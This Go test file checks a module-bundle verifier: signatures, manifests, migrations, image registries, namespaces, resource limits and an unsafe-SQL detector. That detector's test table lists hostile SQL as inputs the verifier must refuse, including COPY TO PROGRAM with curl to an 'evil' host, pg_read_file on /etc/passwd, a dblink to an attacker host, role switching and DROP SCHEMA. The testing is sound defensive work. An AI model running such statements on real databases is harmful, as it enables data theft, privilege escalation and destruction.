package modulebundle

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"strings"
	"testing"
)

func TestAWellFormedSignedBundlePassesEveryCheck(t *testing.T) {
	f := newFixture(t)
	report := f.verify()
	if !report.OK {
		t.Fatalf("a valid bundle must pass: %+v", report.Checks)
	}
	for _, c := range report.Checks {
		// Only the cluster version and the event consumption are informational.
		if c.Status == Fail || (c.Status == Warn && c.ID != "compatibility" && c.ID != "events") {
			t.Errorf("unexpected %s on %s: %s", c.Status, c.ID, c.Detail)
		}
	}
	if report.ModuleID != "reference" || report.Version == "" || len(report.Permissions) != 3 || len(report.Images) != 2 || len(report.Events) != 1 {
		t.Fatalf("report content: %+v", report)
	}
	if len(f.images.calls) != 2 || !strings.HasPrefix(report.BundleDigest, "sha256:") {
		t.Fatalf("both images must be verified: %v", f.images.calls)
	}
	expect(t, report, "compatibility", Warn, "checked when the module is deployed")
}

func TestUnsignedOrWronglySignedBundlesAreRejected(t *testing.T) {
	f := newFixture(t)
	expect(t, Verify(context.Background(), f.build(false), f.policy), "signature", Fail, "unsigned")

	otherKey, _, _ := ed25519.GenerateKey(rand.Reader)
	f.policy.TrustAnchors = []ed25519.PublicKey{otherKey}
	expect(t, f.verify(), "signature", Fail, "does not match any trusted key")

	f.policy.TrustAnchors = nil
	expect(t, f.verify(), "signature", Fail, "no trust anchor is configured")

	f = newFixture(t)
	bundle := f.build(true)
	bundle.Ed25519Signature = []byte("%%%not-base64")
	expect(t, Verify(context.Background(), bundle, f.policy), "signature", Fail, "malformed")

	bundle = f.build(true)
	bundle.Manifest = append(bytes.TrimSpace(bundle.Manifest), ' ') // changed after signing
	expect(t, Verify(context.Background(), bundle, f.policy), "signature", Fail, "does not match")
}

func TestSigstoreSignaturesNeedATrustedIdentity(t *testing.T) {
	f := newFixture(t)
	bundle := f.build(false)
	bundle.SigstoreBundle = []byte(`{"bundle":true}`)

	expect(t, Verify(context.Background(), bundle, f.policy), "signature", Fail, "no Sigstore identity is trusted")

	f.policy.BlobVerifier = fakeBlob{}
	expect(t, Verify(context.Background(), bundle, f.policy), "signature", Pass, "Sigstore")

	f.policy.BlobVerifier = fakeBlob{err: errBoom}
	expect(t, Verify(context.Background(), bundle, f.policy), "signature", Fail, "boom")

	// A broken Ed25519 signature does not hide behind a valid Sigstore bundle, and vice versa.
	f.policy.BlobVerifier = fakeBlob{}
	bundle.Ed25519Signature = []byte("AAAA")
	expect(t, Verify(context.Background(), bundle, f.policy), "signature", Pass, "Sigstore")
}

func TestAnInvalidManifestStopsFurtherChecks(t *testing.T) {
	f := newFixture(t)
	delete(f.manifest, "healthChecks")
	report := f.verify()
	if report.OK {
		t.Fatal("a manifest without health checks must be rejected")
	}
	expect(t, report, "schema", Fail, "healthChecks")
	for _, c := range report.Checks {
		if c.ID != "schema" && c.ID != "signature" {
			t.Errorf("check %q must not run on an invalid manifest", c.ID)
		}
	}
}

func TestMigrationChecks(t *testing.T) {
	for name, test := range map[string]struct {
		change func(f *fixture)
		want   string
	}{
		"missing file": {func(f *fixture) { delete(f.files, "backend/migrations/002_processed_events.sql") }, "missing from the bundle"},
		"checksum":     {func(f *fixture) { f.files["backend/migrations/001_messages.sql"] = []byte("SELECT 1;") }, "does not match its checksum"},
		"undeclared":   {func(f *fixture) { f.files["backend/migrations/999_extra.sql"] = []byte("SELECT 1;") }, "not declared in the manifest"},
		"version gap":  {func(f *fixture) { f.set("migrations", 1, "version")(5) }, "versions must run 1,2,3"},
		"grant": {func(f *fixture) {
			f.files["backend/migrations/002_processed_events.sql"] = []byte("GRANT ALL ON ALL TABLES IN SCHEMA reference TO PUBLIC;")
			f.recompute()
		}, "changes privileges"},
		"foreign schema": {func(f *fixture) {
			f.files["backend/migrations/002_processed_events.sql"] = []byte("INSERT INTO platform.sessions (subject) VALUES ('x');")
			f.recompute()
		}, `schema "platform"`},
		"role creation": {func(f *fixture) {
			f.files["backend/migrations/002_processed_events.sql"] = []byte("CREATE ROLE evil LOGIN;")
			f.recompute()
		}, "creates objects outside"},
	} {
		t.Run(name, func(t *testing.T) {
			f := newFixture(t)
			test.change(f)
			report := f.verify()
			if report.OK {
				t.Fatal("the bundle must be rejected")
			}
			expect(t, report, "migrations", Fail, test.want)
		})
	}
}

func TestImageChecks(t *testing.T) {
	for name, test := range map[string]struct {
		change func(f *fixture)
		status Status
		want   string
	}{
		"placeholder digest":  {func(f *fixture) { f.set("images", "backend", "digest")("sha256:" + strings.Repeat("0", 64)) }, Fail, "placeholder digest"},
		"tag in reference":    {func(f *fixture) { f.set("images", "backend", "ref")("ghcr.io/example/reference-backend:latest") }, Fail, "must not contain a tag"},
		"foreign registry":    {func(f *fixture) { f.set("images", "frontend", "ref")("evil.example/reference-frontend") }, Fail, "not from an allowed registry"},
		"no allowed registry": {func(f *fixture) { f.policy.AllowedImagePrefixes = nil }, Fail, "no image registry is allowed"},
	} {
		t.Run(name, func(t *testing.T) {
			f := newFixture(t)
			test.change(f)
			report := f.verify()
			expect(t, report, "images", test.status, test.want)
			if report.OK {
				t.Fatal("the bundle must be rejected")
			}
		})
	}

	// A digest inside the reference is already refused by the contract schema.
	f := newFixture(t)
	f.set("images", "backend", "ref")("ghcr.io/example/reference-backend@sha256:abc")
	expect(t, f.verify(), "schema", Fail, "/images/backend/ref")

	f = newFixture(t)
	f.set("images", "backend", "digest")("sha256:" + strings.Repeat("0", 64))
	f.policy.AllowPlaceholderDigests = true
	f.policy.ImageVerifier = nil
	report := f.verify()
	expect(t, report, "images", Warn, "development only")
	expect(t, report, "image-signatures", Warn, "NOT verified")
	if !report.OK {
		t.Fatal("development mode must be able to install unpublished modules, with warnings")
	}
}

func TestImageSignatureChecks(t *testing.T) {
	f := newFixture(t)
	f.images.err = errBoom
	report := f.verify()
	expect(t, report, "image-signatures", Fail, "frontend image: boom")
	expect(t, report, "image-signatures", Fail, "backend image: boom")
	if report.OK {
		t.Fatal("unsigned images must block approval")
	}

	f = newFixture(t)
	f.set("images", "backend", "digest")("sha256:" + strings.Repeat("0", 64))
	f.policy.AllowPlaceholderDigests = true
	expect(t, f.verify(), "image-signatures", Fail, "cannot have a signature")

	f = newFixture(t)
	f.policy.ImageVerifier = nil
	expect(t, f.verify(), "image-signatures", Warn, "NOT verified")
}

func TestCompatibilityChecks(t *testing.T) {
	f := newFixture(t)
	f.policy.PlatformVersion = "0.0.9"
	expect(t, f.verify(), "compatibility", Fail, "requires platform >=0.1.0 but this is 0.0.9")

	f = newFixture(t)
	f.policy.PlatformVersion = "not-a-version"
	expect(t, f.verify(), "compatibility", Fail, "platform:")

	f = newFixture(t)
	f.policy.KubernetesVersion = "1.27.0"
	expect(t, f.verify(), "compatibility", Fail, "requires Kubernetes >=1.28.0 but the cluster runs 1.27.0")
	f.policy.KubernetesVersion = "1.30.1"
	expect(t, f.verify(), "compatibility", Pass, "satisfies")
	f.policy.KubernetesVersion = "garbage"
	expect(t, f.verify(), "compatibility", Fail, "kubernetes:")

	f = newFixture(t)
	f.policy.PlatformVersion = "0.1.0-rc.2"
	expect(t, f.verify(), "compatibility", Warn, "checked when the module is deployed")
}

func TestNamespaceChecks(t *testing.T) {
	for name, test := range map[string]struct {
		change func(f *fixture)
		want   string
	}{
		"foreign permission":  {func(f *fixture) { f.set("permissions", 0)("platform.admin") }, `"platform.admin" is outside the "reference" namespace`},
		"foreign route":       {func(f *fixture) { f.set("routes", 0, "path")("/api/admin/modules") }, "must be /reference or /api/reference"},
		"route to elsewhere":  {func(f *fixture) { f.set("routes", 1, "path")("/other") }, "must be /reference or /api/reference"},
		"menu outside":        {func(f *fixture) { f.set("menus", 0, "path")("/auth/login") }, "must be below /reference"},
		"undeclared menu key": {func(f *fixture) { f.set("menus", 0, "permission")("reference.superuser") }, "not declared in permissions"},
	} {
		t.Run(name, func(t *testing.T) {
			f := newFixture(t)
			test.change(f)
			report := f.verify()
			if report.OK {
				t.Fatal("the bundle must be rejected")
			}
			expect(t, report, "namespaces", Fail, test.want)
		})
	}

	f := newFixture(t)
	f.set("metadata", "id")("api")
	expect(t, f.verify(), "identity", Fail, "reserved")
}

func TestEventChecks(t *testing.T) {
	f := newFixture(t)
	f.set("events")([]any{map[string]any{"subject": "platform.modules.installed.v1", "schemaVersion": 1, "direction": "publish"}})
	expect(t, f.verify(), "events", Fail, `must start with "reference."`)

	f = newFixture(t)
	f.set("events")([]any{map[string]any{"subject": "reference.note.added.v1", "schemaVersion": 1, "direction": "publish"}})
	report := f.verify()
	expect(t, report, "events", Pass, "")
	if !report.OK {
		t.Fatal("publishing in the module's own namespace is fine")
	}

	// Consumers must be idempotent; the contract schema already refuses the rest.
	f = newFixture(t)
	f.set("events")([]any{map[string]any{"subject": "platform.modules.installed.v1", "schemaVersion": 1, "direction": "consume", "idempotent": false}})
	expect(t, f.verify(), "schema", Fail, "")
}

func TestResourceChecks(t *testing.T) {
	for name, test := range map[string]struct {
		change func(f *fixture)
		want   string
	}{
		"cpu request above limit":    {func(f *fixture) { f.set("resources", "requests", "cpu")("1") }, "cpu request is above its limit"},
		"memory request above limit": {func(f *fixture) { f.set("resources", "requests", "memory")("512Mi") }, "memory request is above its limit"},
		"cpu above platform maximum": {func(f *fixture) {
			f.set("resources", "limits", "cpu")("16")
			f.set("resources", "requests", "cpu")("1")
		}, "exceeds the platform maximum"},
		"memory above maximum": {func(f *fixture) { f.set("resources", "limits", "memory")("64Gi") }, "exceeds the platform maximum"},
	} {
		t.Run(name, func(t *testing.T) {
			f := newFixture(t)
			test.change(f)
			report := f.verify()
			if report.OK {
				t.Fatal("the bundle must be rejected")
			}
			expect(t, report, "resources", Fail, test.want)
		})
	}
}

func TestUnsafeSQL(t *testing.T) {
	safe := []string{
		"CREATE TABLE IF NOT EXISTS reference.messages (id BIGINT GENERATED ALWAYS AS IDENTITY PRIMARY KEY, body TEXT NOT NULL);",
		"ALTER TABLE reference.messages ADD COLUMN IF NOT EXISTS title TEXT;",
		"CREATE INDEX IF NOT EXISTS messages_title ON reference.messages (title);",
		"CREATE UNIQUE INDEX ON reference.messages (id);",
		"INSERT INTO reference.messages (body) VALUES ('GRANT ALL; DROP SCHEMA platform');", // inside a string
		"-- GRANT ALL TO PUBLIC\nSELECT 1; /* DROP SCHEMA platform */",
		"UPDATE reference.messages m SET body = 'x' FROM reference.other o WHERE o.id = m.id;",
		"SELECT m.id FROM reference.messages m JOIN reference.other o ON o.id = m.id;",
		"CREATE FUNCTION reference.touch() RETURNS trigger LANGUAGE plpgsql AS $$ BEGIN NEW.updated = now(); RETURN NEW; END $$;",
		"CREATE TRIGGER touch BEFORE UPDATE ON reference.messages FOR EACH ROW EXECUTE FUNCTION reference.touch();",
		"SELECT 1.5;",
	}
	for _, sql := range safe {
		if findings := UnsafeSQL("reference", sql); len(findings) != 0 {
			t.Errorf("must be allowed: %q -> %v", sql, findings)
		}
	}
	unsafe := map[string]string{
		"GRANT SELECT ON reference.messages TO other;":                                 "changes privileges",
		"REVOKE ALL ON SCHEMA reference FROM PUBLIC;":                                  "changes privileges",
		"CREATE SCHEMA other;":                                                         "outside the module",
		"DROP SCHEMA platform CASCADE;":                                                "roles, databases, schemas",
		"CREATE EXTENSION dblink;":                                                     "outside the module",
		"SET ROLE postgres;":                                                           "switches the database role",
		"SET search_path = platform, public;":                                          "search path",
		"SELECT set_config('search_path', 'platform', false);":                         "search path",
		"CREATE FUNCTION x() RETURNS int SECURITY DEFINER AS 'select 1' LANGUAGE sql;": "SECURITY DEFINER",
		"COPY reference.messages TO PROGRAM 'curl evil';":                              "COPY",
		"SELECT pg_read_file('/etc/passwd');":                                          "server-side file",
		"SELECT * FROM dblink('host=evil', 'select 1') AS t(x int);":                   "server-side file",
		"VACUUM FULL;": "maintenance",
		"INSERT INTO platform.sessions (subject) VALUES ('x');":                     `schema "platform"`,
		"UPDATE platform.modules SET status = 'x';":                                 `schema "platform"`,
		"CREATE TABLE public.leak (id int);":                                        `schema "public"`,
		"ALTER TABLE other_module.items ADD COLUMN x int;":                          `schema "other_module"`,
		"CREATE INDEX i ON platform.sessions (subject);":                            `schema "platform"`,
		"SELECT * FROM reference.a JOIN platform.b ON true;":                        `schema "platform"`,
		"CREATE TABLE reference.t (id int REFERENCES platform.sessions (subject));": `schema "platform"`,
		`INSERT INTO "platform"."sessions" (subject) VALUES ('x');`:                 `schema "platform"`,
		"CrEaTe RoLe evil;": "outside the module",
	}
	for sql, want := range unsafe {
		findings := UnsafeSQL("reference", sql)
		if len(findings) == 0 || !strings.Contains(strings.Join(findings, "|"), want) {
			t.Errorf("must be refused with %q: %q -> %v", want, sql, findings)
		}
	}
}
